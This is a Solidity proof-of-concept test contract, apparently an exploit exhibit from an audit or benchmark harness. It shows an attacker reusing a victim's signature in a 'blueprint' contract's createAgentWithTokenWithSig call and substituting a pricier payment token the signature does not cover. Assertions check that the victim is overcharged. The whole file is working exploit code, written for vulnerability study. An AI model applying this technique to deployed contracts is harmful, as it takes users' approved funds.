// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L13b1_r2 is ExhibitHarness {
    MockERC20 private cheapToken;
    MockERC20 private expensiveToken;
    address private victim;
    address private attacker = address(0xBAD);

    bytes32 private constant MY_PROJECT_ID = keccak256("L01-project");
    string private constant BASE64_PROPOSAL = "base64Proposal";
    string private constant SERVER_URL = "https://app.crestal.network";

    function exploit() internal override {
        cheapToken = new MockERC20();
        expensiveToken = new MockERC20();
        victim = vm.addr(0xA11CE);

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);

        _setup();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(expensiveToken));
        _measureToken(address(cheapToken));

        (bytes memory sig,) = _sign();
        uint256 victimBefore = expensiveToken.balanceOf(victim);
        uint256 feeBefore = expensiveToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            MY_PROJECT_ID,
            BASE64_PROPOSAL,
            address(0),
            SERVER_URL,
            address(expensiveToken),
            sig
        );

        assertEq(
            expensiveToken.balanceOf(victim),
            victimBefore - 1000,
            "victim was not charged the substituted expensive token"
        );
        assertEq(
            expensiveToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            feeBefore + 1000,
            "fee was not extracted in the substituted token"
        );
        assertEq(cheapToken.balanceOf(victim), 100000, "intended cheap token should be untouched");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(cheapToken));
        blueprint.addPaymentAddress(address(expensiveToken));
        blueprint.setCreateAgentTokenCost(address(cheapToken), 100);
        blueprint.setCreateAgentTokenCost(address(expensiveToken), 1000);

        cheapToken.mint(victim, 100000);
        expensiveToken.mint(victim, 100000);

        vm.startPrank(victim);
        cheapToken.approve(address(blueprint), type(uint256).max);
        expensiveToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _sign() private view returns (bytes memory sig, address signer) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(MY_PROJECT_ID, BASE64_PROPOSAL, SERVER_URL);
        uint256 pk = 0xA11CE;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
        signer = vm.addr(pk);
    }
}

